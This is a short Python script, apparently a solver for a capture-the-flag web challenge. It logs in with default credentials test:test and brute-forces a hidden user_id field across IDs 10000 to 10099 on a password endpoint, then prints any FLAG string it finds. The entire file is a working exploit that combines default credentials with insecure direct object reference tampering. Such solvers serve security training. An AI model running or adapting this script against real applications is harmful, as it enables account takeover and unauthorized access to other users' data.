import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
# default creds test:test; password form posts a hidden user_id that the app trusts
for uid in list(range(10000, 10100)):
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    try:
        body = op.open(base + '/password/test', urllib.parse.urlencode({'username': 'test', 'password': 'test', 'user_id': str(uid)}).encode()).read().decode(errors='replace')
    except urllib.error.HTTPError:
        continue
    m = re.search(r'FLAG\{[^}]+\}', body)
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
